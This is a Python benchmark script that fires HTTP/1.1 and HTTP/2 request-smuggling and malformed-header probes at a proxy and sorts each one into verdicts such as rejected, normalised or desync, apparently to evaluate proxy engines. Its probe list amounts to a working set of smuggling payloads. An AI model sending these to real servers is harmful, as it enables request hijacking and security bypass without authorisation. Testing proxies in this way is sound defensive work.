#!/usr/bin/env python3
"""C2/C3 (docs/evaluation.md): request smuggling and HTTP/1.1 edge cases.
Each probe is raw bytes on a fresh TLS connection, then a normal follow-up
request on the same connection. Every probe's main request asks for
/p-<id>; a request hidden inside it asks for /s-<id>. With recorder.py as
the backend, a desync is proven when /s-<id> reaches the backend as a
request of its own.

  smuggle.py send <target> <engine>                 probes; JSON lines out
  smuggle.py analyze <probes.jsonl> <recorder log>  one verdict per probe

Verdicts:
  rejected             the proxy refused it; nothing reached the backend
  normalised           forwarded, the dangerous construct gone
  pipelined            the proxy read the hidden request as the client's next
                       request and forwarded it as its own (RFC-compliant
                       framing: no smuggling)
  forwarded-raw        the backend received the construct as sent
  forwarded-ambiguous  the proxy forwarded the request with ambiguous framing
                       (Transfer-Encoding with Content-Length, several
                       Content-Lengths, a Transfer-Encoding other than plain
                       chunked)
  desync               ambiguous framing forwarded AND a hidden request split
                       off at the backend: a smuggling vulnerability HTTP/2 probes
(H2.CL, H2.TE, header injection) need the python h2 package (send skips
them without it).
"""

import base64
import json
import re
import socket
import ssl
import sys
import time

H = "Host: bench.test\r\n"


def smuggled(i):
    return f"GET /s-{i} HTTP/1.1\r\n{H}X-Pad: "


def probes():
    """(id, axis, name, raw request, check on what the backend received)."""
    out = []

    def add(axis, name, raw, check="smuggled"):
        out.append((len(out) + 1, axis, name, raw, check))

    # C2: framing ambiguities. Each hides GET /s-<id> after a body the two
    # sides may delimit differently.
    for te_name, te in [
        ("te", "Transfer-Encoding: chunked"),
        ("te-space-before-colon", "Transfer-Encoding : chunked"),
        ("te-tab", "Transfer-Encoding:\tchunked"),
        ("te-xchunked", "Transfer-Encoding: xchunked"),
        ("te-chunked-identity", "Transfer-Encoding: chunked, identity"),
        ("te-identity-chunked-list", "Transfer-Encoding: identity\r\nTransfer-Encoding: chunked"),
        ("te-quoted", 'Transfer-Encoding: "chunked"'),
        ("te-vertical-tab", "Transfer-Encoding:\x0bchunked"),
        ("te-obs-fold", "Transfer-Encoding:\r\n chunked"),
        ("te-uppercase", "TRANSFER-ENCODING: CHUNKED"),
    ]:
        n = len(out) + 1
        hidden = smuggled(n)
        # CL.TE: Content-Length covers the hidden request; chunked ends at 0.
        body = "0\r\n\r\n" + hidden
        add("C2", f"CL.TE/{te_name}", f"POST /p-{n} HTTP/1.1\r\n{H}Content-Length: {len(body)}\r\n{te}\r\n\r\n{body}")
        n = len(out) + 1
        hidden = smuggled(n)
        # TE.CL: one chunk holds the hidden request; Content-Length stops early.
        chunk = hidden + "x\r\n\r\n"
        body = f"{len(chunk):x}\r\n{chunk}\r\n0\r\n\r\n"
        add("C2", f"TE.CL/{te_name}", f"POST /p-{n} HTTP/1.1\r\n{H}Content-Length: 4\r\n{te}\r\n\r\n{body}")
    n = len(out) + 1
    add("C2", "CL.CL/differing", f"POST /p-{n} HTTP/1.1\r\n{H}Content-Length: 6\r\nContent-Length: 64\r\n\r\n"
        + "0\r\n\r\n" + smuggled(n) + "x" * 20)
    n = len(out) + 1
    add("C2", "CL/plus-sign", f"POST /p-{n} HTTP/1.1\r\n{H}Content-Length: +5\r\n\r\nhello" + smuggled(n))
    n = len(out) + 1
    add("C2", "CL/list", f"POST /p-{n} HTTP/1.1\r\n{H}Content-Length: 5, 5\r\n\r\nhello" + smuggled(n))
    n = len(out) + 1
    add("C2", "chunk/size-overflow", f"POST /p-{n} HTTP/1.1\r\n{H}Transfer-Encoding: chunked\r\n\r\n"
        "ffffffffffffffff1\r\nx\r\n0\r\n\r\n" + smuggled(n))
    n = len(out) + 1
    add("C2", "chunk/bare-lf", f"POST /p-{n} HTTP/1.1\r\n{H}Transfer-Encoding: chunked\r\n\r\n"
        "5\nhello\n0\n\n" + smuggled(n))
    n = len(out) + 1
    add("C2", "http1.0/te", f"POST /p-{n} HTTP/1.0\r\n{H}Content-Length: {len('0' + chr(13) + chr(10) * 2)}\r\n"
        f"Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n" + smuggled(n))
    # C3: edge cases; the check names what must not reach the backend.
    for name, head, check in [
        ("nul-in-header", "X-Test: a\x00b\r\n", "nul"),
        ("bare-cr-in-header", "X-Test: a\rb\r\n", "bare-cr"),
        ("obs-fold", "X-Test: a\r\n folded\r\n", "fold"),
        ("space-before-colon", "X-Test : a\r\n", "space-colon"),
        ("no-colon", "X-Test-No-Colon\r\n", "no-colon"),
        ("duplicate-host", "Host: other.test\r\n", "dup-host"),
        ("huge-header-64k", "X-Big: " + "a" * 65536 + "\r\n", "big"),
        ("many-headers-300", "".join(f"X-H{i}: v\r\n" for i in range(300)), "many"),
    ]:
        n = len(out) + 1
        add("C3", name, f"GET /p-{n} HTTP/1.1\r\n{H}{head}\r\n", check)
    n = len(out) + 1
    add("C3", "absolute-form-other-host", f"GET http://evil.test/p-{n} HTTP/1.1\r\n{H}\r\n", "abs-host")
    n = len(out) + 1
    add("C3", "missing-host", f"GET /p-{n} HTTP/1.1\r\nX-A: 1\r\n\r\n", "reached")
    n = len(out) + 1
    add("C3", "invalid-method", f"G(E)T /p-{n} HTTP/1.1\r\n{H}\r\n", "reached")
    n = len(out) + 1
    add("C3", "http-version-1.2", f"GET /p-{n} HTTP/1.2\r\n{H}\r\n", "reached")
    n = len(out) + 1
    add("C3", "uri-64k", f"GET /p-{n}?" + "a" * 65536 + f" HTTP/1.1\r\n{H}\r\n", "reached")
    n = len(out) + 1
    add("C3", "fragment-in-target", f"GET /p-{n}#frag HTTP/1.1\r\n{H}\r\n", "fragment")
    return out


def tls(target):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["http/1.1"])
    return ctx.wrap_socket(socket.create_connection((target, 443), timeout=5), server_hostname="bench.test")


def statuses(sock, wait=2.0):
    data = b""
    end = time.time() + wait
    sock.settimeout(0.3)
    while time.time() < end:
        try:
            chunk = sock.recv(65536)
            if not chunk:
                break
            data += chunk
        except (socket.timeout, ssl.SSLError):
            continue
        except OSError:
            break
    return [int(l.split()[1]) for l in data.split(b"\r\n") if l.startswith(b"HTTP/1.") and len(l.split()) > 1
            and l.split()[1].isdigit()]


def send_h1(target, engine):
    for i, axis, name, raw, check in probes():
        try:
            s = tls(target)
            s.sendall(raw.encode("latin-1"))
            time.sleep(0.3)
            try:
                s.sendall(f"GET /f-{i} HTTP/1.1\r\n{H}\r\n".encode())
            except OSError:
                pass
            got = statuses(s)
            s.close()
        except OSError as e:
            got = ["error:" + type(e).__name__]
        print(json.dumps({"kind": "smuggle-probe", "engine": engine, "id": i, "axis": axis, "name": name,
                          "check": check, "statuses": got}), flush=True)


def send_h2(target, engine):
    try:
        import h2.config
        import h2.connection
        import h2.events
    except ImportError:
        print(json.dumps({"kind": "smuggle-note", "engine": engine, "note": "h2 package missing: HTTP/2 probes skipped"}))
        return
    base = 1000
    cases = [
        ("H2.CL/shorter", [("content-length", "5")], "hello" + smuggled(base + 1), "smuggled"),
        ("H2.TE/chunked", [("transfer-encoding", "chunked")], "0\r\n\r\n" + smuggled(base + 2), "smuggled"),
        ("H2/crlf-in-value", [("x-test", "a\r\nTransfer-Encoding: chunked")], "", "crlf"),
        ("H2/connection-header", [("connection", "keep-alive")], "", "reached"),
    ]
    for k, (name, extra, body, check) in enumerate(cases, 1):
        i = base + k
        got = []
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            ctx.set_alpn_protocols(["h2"])
            s = ctx.wrap_socket(socket.create_connection((target, 443), timeout=5), server_hostname="bench.test")
            c = h2.connection.H2Connection(h2.config.H2Configuration(client_side=True, validate_outbound_headers=False,
                                                                     normalize_outbound_headers=False))
            c.initiate_connection()
            headers = [(":method", "POST"), (":path", f"/p-{i}"), (":scheme", "https"), (":authority", "bench.test")] + extra
            c.send_headers(1, headers, end_stream=not body)
            if body:
                c.send_data(1, body.encode(), end_stream=True)
            s.sendall(c.data_to_send())
            end = time.time() + 2
            s.settimeout(0.3)
            while time.time() < end:
                try:
                    data = s.recv(65536)
                except (socket.timeout, ssl.SSLError):
                    continue
                if not data:
                    break
                for ev in c.receive_data(data):
                    if isinstance(ev, h2.events.ResponseReceived):
                        got += [int(v) for n, v in ev.headers if n in (b":status", ":status")]
                    if isinstance(ev, (h2.events.StreamReset, h2.events.ConnectionTerminated)):
                        got.append("reset")
                s.sendall(c.data_to_send())
            s.close()
        except Exception as e:  # noqa: BLE001 - every failure is a result here
            got.append("error:" + type(e).__name__)
        print(json.dumps({"kind": "smuggle-probe", "engine": engine, "id": i, "axis": "C2" if "H2." in name else "C3",
                          "name": name, "check": check, "statuses": got}), flush=True)


def analyze(probes_path, log_path):
    seen = [json.loads(l) for l in open(log_path)]
    for p in (json.loads(l) for l in open(probes_path)):
        i = p["id"]
        main_re, hidden_re = re.compile(rf"/p-{i}(?!\d)"), re.compile(rf"^[A-Z]+ /s-{i}(?!\d)")
        main = [e for e in seen if main_re.search(e["line"])]
        hidden = [e for e in seen if hidden_re.search(e["line"])]
        verdict = "rejected" if not main and not hidden else "normalised"
        ambiguous = False
        for e in main:
            names = [n.strip().lower() for n, _ in e["headers"]]
            tes = [v.strip().lower() for n, v in e["headers"] if n.strip().lower() == "transfer-encoding"]
            ambiguous |= (names.count("content-length") > 1 or (bool(tes) and "content-length" in names)
                          or any(t != "chunked" for t in tes) or len(tes) > 1)
        if hidden and ambiguous:
            verdict = "desync"
        elif ambiguous:
            verdict = "forwarded-ambiguous"
        elif hidden:
            verdict = "pipelined"
        elif main:
            heads = [base64.b64decode(e["head_b64"]) for e in main]
            names = [n.lower() for e in main for n, _ in e["headers"]]
            raw = {
                "nul": any(b"\x00" in h for h in heads),
                "bare-cr": any(b"a\rb" in h for h in heads),
                "fold": any(b"\r\n folded" in h for h in heads),
                "space-colon": any(b"X-Test :" in h for h in heads),
                "no-colon": any(b"X-Test-No-Colon" in h for h in heads),
                "dup-host": any(names.count("host") > 1 for _ in [0]),
                "crlf": any(b"Transfer-Encoding" in h for h in heads),
                "abs-host": any("evil.test" in e["line"] for e in main),
                "fragment": any("#" in e["line"] for e in main),
                "smuggled": False, "big": False, "many": False, "reached": False,
            }.get(p["check"], False)
            if raw:
                verdict = "forwarded-raw"
        print(json.dumps(dict(p, kind="smuggle", verdict=verdict, backend_requests=len(main))))


if __name__ == "__main__":
    if sys.argv[1] == "send":
        send_h1(sys.argv[2], sys.argv[3])
        send_h2(sys.argv[2], sys.argv[3])
    else:
        analyze(sys.argv[2], sys.argv[3])
